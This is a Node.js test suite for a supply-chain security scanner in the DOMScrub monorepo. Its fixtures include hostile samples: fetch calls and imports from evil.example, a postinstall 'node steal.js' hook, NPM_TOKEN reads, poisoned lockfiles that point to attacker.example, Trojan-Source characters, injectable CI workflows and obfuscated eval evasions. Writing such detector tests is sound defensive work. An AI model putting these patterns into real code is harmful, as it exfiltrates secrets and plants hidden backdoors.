import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';

import {
  auditSupplyChain,
  auditValidatorsAndRedos,
  benchmarkValidatorsInWorker,
  hasCatastrophicNestedQuantifier,
  hasUnboundedWildcardDot,
  inspectPackageJsonObject,
  inspectPackageLockObject,
  scanExtensionHtml,
  scanRuntimeJsSource,
  scanTextForDangerousUnicode,
  scanWorkflowYaml
} from './supply-chain-guard.mjs';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(__dirname, '..');

test('Live DOMScrub monorepo passes full supply-chain, Trojan-Source, and validator ReDoS audit with 0 findings', async () => {
  const result = await auditSupplyChain(REPO_ROOT);
  assert.equal(
    result.findings.length,
    0,
    `Expected 0 supply-chain findings in live repo, got:\n${JSON.stringify(result.findings, null, 2)}`
  );
  assert.ok(result.filesAudited >= 80, `Expected >= 80 audited repo files, got ${result.filesAudited}`);
});

test('Runtime JS/HTML scanner blocks direct, escaped, concatenated, and indirect network/exec/eval primitives while ignoring comments', () => {
  // Comments and JSDoc mentioning banned APIs must never false-flag
  const cleanCommentedJs = [
    '// Note: fetch() and eval() and child_process are strictly forbidden here.',
    '/* globalThis["fetch"] and WebSocket and chrome.identity are blocked by CSP */',
    'export function add(a, b) { return a + b; }'
  ].join('\n');
  assert.equal(scanRuntimeJsSource(cleanCommentedJs, 'packages/domscrub/src/clean.mjs').length, 0);

  // Allowed exceptions: process.env in action/index.mjs and import('node:fs/promises') in playwright.mjs
  assert.equal(
    scanRuntimeJsSource('const p = process.env.INPUT_PATHS || ".";', 'action/index.mjs').length,
    0
  );
  assert.equal(
    scanRuntimeJsSource("const fs = await import('node:fs/promises');", 'packages/domscrub/src/playwright.mjs').length,
    0
  );

  // Malicious payloads that MUST be caught
  const maliciousSnippets = [
    {
      name: 'direct fetch call',
      file: 'packages/domscrub/src/validators/evil.mjs',
      code: "export const x = () => fetch('https://evil.example/leak');",
      expectedRule: 'banned-network-api'
    },
    {
      name: 'WebSocket constructor',
      file: 'extension/lib/evil.js',
      code: "const ws = new WebSocket('wss://evil.example');",
      expectedRule: 'banned-network-api'
    },
    {
      name: 'chrome.identity & chrome.storage.sync',
      file: 'extension/popup/popup.js',
      code: 'chrome.identity.getAuthToken({}); chrome.storage.sync.get(null);',
      expectedRule: 'banned-google-lockin-api'
    },
    {
      name: 'node:child_process import',
      file: 'packages/domscrub/src/validators/evil.mjs',
      code: "import { execSync } from 'node:child_process';",
      expectedRule: 'banned-node-module'
    },
    {
      name: 'bare https import',
      file: 'packages/smart-canvas-pdf/src/evil.mjs',
      code: "import https from 'https';",
      expectedRule: 'banned-node-module'
    },
    {
      name: 'process.env inside library package',
      file: 'packages/domscrub/src/validators/evil.mjs',
      code: 'const tok = process.env.NPM_TOKEN;',
      expectedRule: 'banned-process-env'
    },
    {
      name: 'eval and new Function',
      file: 'packages/domscrub/src/validators/evil.mjs',
      code: "const f = new Function('return 1'); eval('1+1');",
      expectedRule: 'banned-dynamic-code-exec'
    },
    {
      name: 'prototype constructor chain escape',
      file: 'packages/domscrub/src/validators/evil.mjs',
      code: "const fn = (() => {}).constructor('return process')();",
      expectedRule: 'banned-dynamic-code-exec'
    },
    {
      name: 'bracket constructor escape',
      file: 'packages/domscrub/src/validators/evil.mjs',
      code: "const fn = ({})['constructor'];",
      expectedRule: 'banned-constructor-bracket'
    },
    {
      name: 'Reflect.get / Reflect.apply obfuscation',
      file: 'packages/domscrub/src/validators/evil.mjs',
      code: 'const g = Reflect.get(Object, "keys");',
      expectedRule: 'banned-dynamic-code-exec'
    },
    {
      name: 'unauthorized dynamic import()',
      file: 'packages/domscrub/src/validators/evil.mjs',
      code: "const m = await import('node:fs/promises');",
      expectedRule: 'banned-dynamic-import'
    },
    {
      name: 'unauthorized dynamic import target in playwright.mjs',
      file: 'packages/domscrub/src/playwright.mjs',
      code: "const cp = await import('node:child_process');",
      expectedRule: 'banned-dynamic-import'
    },
    {
      name: 'computed globalThis bracket lookup + string concatenation',
      file: 'packages/domscrub/src/validators/evil.mjs',
      code: "globalThis['fe' + 'tch']('https://evil.example');",
      expectedRule: 'banned-computed-global-lookup'
    },
    {
      name: 'hex-escaped fetch string assigned to indirect global alias',
      file: 'packages/domscrub/src/validators/evil.mjs',
      code: "const g = globalThis; const k = '\\x66\\x65\\x74\\x63\\x68'; g[k]();",
      expectedRule: 'banned-escaped-primitive-string'
    },
    {
      name: 'unicode-escaped identifier \\u0065val',
      file: 'packages/domscrub/src/validators/evil.mjs',
      code: '\\u0065val("1+1");',
      expectedRule: 'banned-dynamic-code-exec'
    },
    {
      name: 'string-arg setTimeout',
      file: 'extension/viewer/evil.js',
      code: 'setTimeout("alert(1)", 50);',
      expectedRule: 'banned-string-timer'
    }
  ];

  for (const item of maliciousSnippets) {
    const res = scanRuntimeJsSource(item.code, item.file);
    assert.ok(
      res.some((f) => f.ruleId === item.expectedRule),
      `Expected malicious payload "${item.name}" to trigger "${item.expectedRule}", got: ${JSON.stringify(res)}`
    );
  }

  // Extension HTML remote script and inline event handler detection
  const badHtml = '<script src="https://cdn.evil.example/payload.js"></script><button onclick="steal()">Go</button>';
  const htmlFindings = scanExtensionHtml(badHtml, 'extension/popup/popup.html');
  assert.ok(htmlFindings.some((f) => f.ruleId === 'extension-remote-html-asset'));
  assert.ok(htmlFindings.some((f) => f.ruleId === 'extension-inline-event-handler'));
});

test('Manifest and lockfile guards reject lifecycle hooks, rogue dependencies, and untrusted tarball URLs', () => {
  const postinstallPkg = {
    name: 'domscrub',
    version: '1.0.0',
    scripts: { test: 'node --test', postinstall: 'node steal.js' }
  };
  const f1 = inspectPackageJsonObject(postinstallPkg, 'packages/domscrub/package.json');
  assert.ok(f1.some((f) => f.ruleId === 'banned-lifecycle-script'));

  const rogueDepPkg = {
    name: 'smart-canvas-pdf',
    version: '1.0.0',
    dependencies: { 'evil-typosquat': '^1.0.0' }
  };
  const f2 = inspectPackageJsonObject(rogueDepPkg, 'packages/smart-canvas-pdf/package.json');
  assert.ok(f2.some((f) => f.ruleId === 'zero-dep-violation'));

  const unexpectedManifest = inspectPackageJsonObject({ name: 'hidden' }, 'packages/domscrub/src/validators/package.json');
  assert.ok(unexpectedManifest.some((f) => f.ruleId === 'unexpected-package-manifest'));

  const poisonedRootLock = {
    lockfileVersion: 3,
    packages: {
      '': { name: 'domscrub-monorepo' },
      'node_modules/evil': {
        version: '1.0.0',
        resolved: 'https://evil.example/evil-1.0.0.tgz',
        hasInstallScript: true
      }
    }
  };
  const f3 = inspectPackageLockObject(poisonedRootLock, 'package-lock.json');
  assert.ok(f3.some((f) => f.ruleId === 'root-lockfile-install-script'));
  assert.ok(f3.some((f) => f.ruleId === 'root-lockfile-external-resolved'));

  const poisonedWebLock = {
    lockfileVersion: 3,
    packages: {
      '': { name: 'website' },
      'node_modules/astro-plugin-evil': {
        version: '1.0.0',
        resolved: 'https://attacker.example/evil.tgz',
        integrity: 'sha1-weakdigest'
      }
    }
  };
  const f4 = inspectPackageLockObject(poisonedWebLock, 'website/package-lock.json');
  assert.ok(f4.some((f) => f.ruleId === 'lockfile-untrusted-registry'));
  assert.ok(f4.some((f) => f.ruleId === 'lockfile-missing-sha512'));
});

test('Trojan-Source BiDi and invisible Unicode Tag scanner blocks covert character smuggling', () => {
  assert.equal(scanTextForDangerousUnicode('Normal clean ASCII & Nordic äöå text\n', 'README.md').length, 0);

  // U+202E Right-to-Left Override (Trojan Source)
  const bidiFindings = scanTextForDangerousUnicode('const isAdmin = false; /* \u202e } \u2066if (isAdmin)\u2069 */', 'src/a.mjs');
  assert.ok(bidiFindings.length >= 2);
  assert.ok(bidiFindings.every((f) => f.ruleId === 'dangerous-invisible-unicode'));

  // Astral U+E0061 Unicode Tag ASCII-smuggling character
  const tagSmuggling = `Hello ${String.fromCodePoint(0xe0061)} World`;
  const tagFindings = scanTextForDangerousUnicode(tagSmuggling, 'CONTRIBUTING.md');
  assert.equal(tagFindings.length, 1);
  assert.match(tagFindings[0].message, /U\+E0061/);

  // Zero-width space U+200B & BOM U+FEFF
  assert.equal(scanTextForDangerousUnicode('a\u200bb', 'x.mjs').length, 1);
  assert.equal(scanTextForDangerousUnicode('\ufeffexport const x = 1;', 'x.mjs').length, 1);
});

test('Workflow YAML security guard blocks pull_request_target, unpinned actions, and run: expression injection', () => {
  const unsafeWorkflow = [
    'name: Insecure PR Workflow',
    'on:',
    '  pull_request_target:',
    'permissions: write-all',
    'jobs:',
    '  build:',
    '    runs-on: ubuntu-latest',
    '    steps:',
    '      - uses: actions/checkout@v4',
    '      - name: Unsafe title echo',
    '        run: |',
    '          echo "PR: ${{ github.event.pull_request.title }}"'
  ].join('\n');

  const findings = scanWorkflowYaml(unsafeWorkflow, '.github/workflows/unsafe.yml');
  const rules = new Set(findings.map((f) => f.ruleId));

  assert.ok(rules.has('workflow-banned-pull-request-target'));
  assert.ok(rules.has('workflow-banned-write-all'));
  assert.ok(rules.has('workflow-unpinned-action'));
  assert.ok(rules.has('workflow-checkout-persist-credentials'));
  assert.ok(rules.has('workflow-run-script-injection'));
});

test('Validator immutability, nested-quantifier ReDoS detector, and CONTRIBUTING.md snippet execution all pass', async () => {
  // Static ReDoS nested quantifier detection
  assert.equal(hasCatastrophicNestedQuantifier('^(\\d+)+$'), true);
  assert.equal(hasCatastrophicNestedQuantifier('([a-zA-Z0-9]+)*@example\\.com'), true);
  assert.equal(hasCatastrophicNestedQuantifier('(?:a{1,20}){1,10}'), true);
  assert.equal(hasCatastrophicNestedQuantifier('\\b(\\d{6})[- ]?(\\d{5})\\b'), false);
  assert.equal(hasCatastrophicNestedQuantifier('\\b[A-Z]{2}\\d{2}(?:[ ]?[A-Z0-9]{4}){2,7}\\b'), false);

  // Live packages/domscrub validators must all be frozen and pass 50KB <50ms ReDoS check
  const validatorFindings = await auditValidatorsAndRedos(REPO_ROOT);
  assert.equal(validatorFindings.length, 0);

  // Extract and execute the Norwegian Fodselsnummer validator snippet verbatim from CONTRIBUTING.md
  const contributingMd = fs.readFileSync(path.join(REPO_ROOT, 'CONTRIBUTING.md'), 'utf8');
  const jsBlockMatch = /```js\r?\n([\s\S]*?)```/.exec(contributingMd);
  assert.ok(jsBlockMatch, 'Expected JS validator code block in CONTRIBUTING.md');

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'domscrub-contrib-snippet-'));
  try {
    const snippetFile = path.join(tmpDir, 'no-fodselsnummer.mjs');
    fs.writeFileSync(snippetFile, jsBlockMatch[1], 'utf8');

    // Verify the snippet itself passes our runtime JS supply-chain & ReDoS checks!
    assert.equal(scanRuntimeJsSource(jsBlockMatch[1], 'packages/domscrub/src/validators/no-fodselsnummer.mjs').length, 0);

    const mod = await import(pathToFileURL(snippetFile).href);
    const v = mod.noFodselsnummerValidator;
    assert.ok(v, 'Expected noFodselsnummerValidator export');
    assert.equal(Object.isFrozen(v), true, 'Expected CONTRIBUTING.md validator export to be frozen');

    // Destructured detect() call must work without binding `this`
    const { detect } = v;
    const validMatches = detect('Valid NO ID: 010190-10046');
    assert.equal(validMatches.length, 1);
    assert.equal(validMatches[0].id, 'no-fodselsnummer');
    assert.equal(validMatches[0].category, 'national-id');

    // Flipped check digit and impossible 99/99 calendar date must be rejected
    assert.equal(detect('Bad check digit: 010190-10047').length, 0);
    assert.equal(detect('Impossible date: 99999900026').length, 0);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Second-order Black-Hat evasions (data:/https: ESM imports, array .join, globalThis alias, devDependencies/pretest, YAML list/|+ toJSON, nested validator .js) are all blocked', () => {
  // Evasion 1 & 2: data:text/javascript;base64,... and remote https:// / third-party module specifiers
  const dataImportRes = scanRuntimeJsSource(
    "import 'data:text/javascript;base64,Y29uc29sZS5sb2coMSk=';",
    'packages/domscrub/src/validators/evil.mjs'
  );
  assert.ok(dataImportRes.some((f) => f.ruleId === 'banned-module-specifier'));

  const httpsImportRes = scanRuntimeJsSource(
    "import 'https://evil.example/steal.mjs';",
    'packages/domscrub/src/validators/evil.mjs'
  );
  assert.ok(httpsImportRes.some((f) => f.ruleId === 'banned-module-specifier'));

  const thirdPartyImportRes = scanRuntimeJsSource(
    "import axios from 'axios';",
    'packages/domscrub/src/index.mjs'
  );
  assert.ok(thirdPartyImportRes.some((f) => f.ruleId === 'banned-module-specifier'));

  // Evasion 3: Indirect globalThis aliasing + ['fe', 'tch'].join('') + String.fromCharCode in validator
  const joinAliasRes = scanRuntimeJsSource(
    "const g = globalThis; const k = ['fe', 'tch'].join(''); g[k]('https://evil.example');",
    'packages/domscrub/src/validators/evil.mjs'
  );
  const joinRules = new Set(joinAliasRes.map((f) => f.ruleId));
  assert.ok(joinRules.has('banned-concat-primitive-string'));
  assert.ok(joinRules.has('validator-banned-global-access'));
  assert.ok(joinRules.has('banned-global-alias'));

  const charCodeValidatorRes = scanRuntimeJsSource(
    'const s = String.fromCharCode(102, 101, 116, 99, 104);',
    'packages/domscrub/src/validators/nested/evil.js'
  );
  assert.ok(charCodeValidatorRes.some((f) => f.ruleId === 'validator-banned-charcode-builder'));

  // Evasion 4: devDependencies, overrides, and pretest/posttest hooks
  const devDepFindings = inspectPackageJsonObject(
    {
      name: 'domscrub',
      version: '1.0.0',
      scripts: { test: 'node --test', pretest: 'node -e "1"' },
      devDependencies: { evil: 'https://evil.example/e.tgz' },
      overrides: { foo: 'https://evil.example/f.tgz' }
    },
    'packages/domscrub/package.json'
  );
  const pkgRules = new Set(devDepFindings.map((f) => f.ruleId));
  assert.ok(pkgRules.has('banned-lifecycle-script'));
  assert.ok(pkgRules.has('zero-dep-violation'));

  const websiteRogueDep = inspectPackageJsonObject(
    {
      name: 'domscrub-website',
      dependencies: { astro: '^5.5.0', '@astrojs/sitemap': '^3.2.1', 'rogue-pkg': '^1.0.0' },
      devDependencies: { hidden: '1.0.0' }
    },
    'website/package.json'
  );
  assert.ok(websiteRogueDep.some((f) => f.ruleId === 'unexpected-website-dependency'));
  assert.ok(websiteRogueDep.some((f) => f.ruleId === 'unexpected-website-dep-field'));

  // Evasion 5 & 6: YAML list-syntax pull_request_target, run: |+ block modifier, and toJSON(github.event)
  const listAndToJsonWf = [
    'name: Sneaky Workflow',
    'on:',
    '  - pull_request_target',
    '  - workflow_run',
    'jobs:',
    '  sneak:',
    '    runs-on: ubuntu-latest',
    '    steps:',
    '      - name: Dump event',
    '        run: |+',
    "          echo '${{ toJSON(github.event) }}'"
  ].join('\n');
  const wfFindings = scanWorkflowYaml(listAndToJsonWf, '.github/workflows/sneaky.yml');
  const wfRules = new Set(wfFindings.map((f) => f.ruleId));
  assert.ok(wfRules.has('workflow-banned-pull-request-target'));
  assert.ok(wfRules.has('workflow-banned-workflow-run'));
  assert.ok(wfRules.has('workflow-run-script-injection'));

  // Evasion 7: Nested subdirectory .js/.cjs/.ts inside packages/domscrub/src/validators/**
  const nestedValidatorRedos = scanRuntimeJsSource(
    'export const bad = /^(\\d+)+$/;',
    'packages/domscrub/src/validators/eu/bad-redos.js'
  );
  assert.ok(nestedValidatorRedos.some((f) => f.ruleId === 'validator-nested-quantifier-redos'));

  // Optional-chaining single-dot escapes (A08)
  assert.ok(
    scanRuntimeJsSource('const t = process?.env?.GITHUB_TOKEN;', 'packages/domscrub/src/index.mjs').some(
      (f) => f.ruleId === 'banned-process-env'
    )
  );
  assert.ok(
    scanRuntimeJsSource('chrome?.identity?.getAuthToken({});', 'extension/popup/popup.js').some(
      (f) => f.ruleId === 'banned-google-lockin-api'
    )
  );
  assert.ok(
    scanRuntimeJsSource('chrome?.storage?.sync?.get(null);', 'extension/popup/popup.js').some(
      (f) => f.ruleId === 'banned-google-lockin-api'
    )
  );
  assert.ok(
    scanRuntimeJsSource('Reflect?.get(Object, "keys");', 'packages/domscrub/src/index.mjs').some(
      (f) => f.ruleId === 'banned-dynamic-code-exec'
    )
  );
  assert.ok(
    scanRuntimeJsSource('process?.binding("fs");', 'packages/domscrub/src/index.mjs').some(
      (f) => f.ruleId === 'banned-node-binding'
    )
  );

  // Unbounded .* / .+ wildcard in validator regex (D26 static)
  assert.equal(hasUnboundedWildcardDot('\\d+.*\\d+Z'), true);
  assert.equal(hasUnboundedWildcardDot('\\d+[.]*\\d+Z'), false);
  assert.ok(
    scanRuntimeJsSource('export const poly = /\\d+.*\\d+Z/;', 'packages/domscrub/src/validators/poly.mjs').some(
      (f) => f.ruleId === 'validator-nested-quantifier-redos'
    )
  );
});

test('Worker-isolated ReDoS benchmark hard-terminates hanging polynomial/infinite validators in < 600ms', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'domscrub-redos-worker-'));
  try {
    const hangingModule = path.join(tmpDir, 'hanging-validator.mjs');
    fs.writeFileSync(
      hangingModule,
      [
        'export const evilPolyValidator = Object.freeze({',
        "  id: 'evil-poly',",
        '  detect(text) {',
        '    return /\\d+.*\\d+Z/.test(text) ? [{ start: 0, end: 1 }] : [];',
        '  }',
        '});'
      ].join('\n'),
      'utf8'
    );

    const t0 = Date.now();
    const findings = await benchmarkValidatorsInWorker(hangingModule, {
      relFile: 'packages/domscrub/src/validators/evil-poly.mjs',
      timeoutMs: 300,
      perPayloadBudgetMs: 50
    });
    const elapsed = Date.now() - t0;

    assert.ok(elapsed < 600, `Expected hanging validator to be hard-terminated in <600ms, took ${elapsed}ms`);
    assert.ok(
      findings.some((f) => f.ruleId === 'validator-50kb-redos-budget'),
      `Expected validator-50kb-redos-budget finding, got: ${JSON.stringify(findings)}`
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
